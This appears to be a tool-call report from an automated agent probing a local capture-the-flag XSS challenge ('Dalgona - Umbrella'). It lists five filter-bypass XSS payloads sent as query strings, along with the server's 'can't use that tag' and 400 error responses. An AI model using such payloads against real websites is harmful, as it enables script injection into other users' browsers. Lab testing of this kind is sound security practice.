# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: raw_char_non_setter_xss_test
- **Call ID**: 3ETRZJDWTsxV7EmeGBoz8wx7l1e

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32830
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=<img/src=x onerror=alert`XSS`>
    /page?name=<svg/onload=alert`XSS`>
    /page?name=<body/onload=alert`XSS`>
    /page?name=" autofocus onfocus=alert`XSS` "
    /page?name=<details/open/ontoggle=alert`XSS`>
redirect-times: 0
regexp-match: (?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<details/open/ontoggle=alert`XSS`> -> Status: 200, Size: 816 bytes
[info] [3/5] /page?name=<body/onload=alert`XSS`> -> Status: 200, Size: 816 bytes
[info] [4/5] /page?name=" autofocus onfocus=alert`XSS` " -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=<svg/onload=alert`XSS`> -> Status: 200, Size: 816 bytes
[info] [1/5] /page?name=<img/src=x onerror=alert`XSS`> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1153621258.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<details/open/ontoggle=alert`XSS`>
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:10:26 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=<body/onload=alert`XSS`>
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:10:26 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=" autofocus onfocus=alert`XSS` "
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=" autofocus onfocus=alert`XSS` " HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=" autofocus onfocus=alert`XSS` " HTTP/1.1').
                                                                            ^~~~~~                  
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name=<svg/onload=alert`XSS`>
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:10:26 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=<img/src=x onerror=alert`XSS`>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;img/src=x onerror=alert`XSS`&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;img/src=x onerror=alert`XSS`&gt; HTTP/1.1').
                                                                              ^~~~~~                    
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<details/open/ontoggle=alert`XSS`>      200      816       
[info] 3      /page?name=<body/onload=alert`XSS`>                200      816       
[info] 4      /page?name=" autofocus onfocus=alert`XSS` "        0        0         
[info] 2      /page?name=<svg/onload=alert`XSS`>                 200      816       
[info] 1      /page?name=<img/src=x onerror=alert`XSS`>          0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
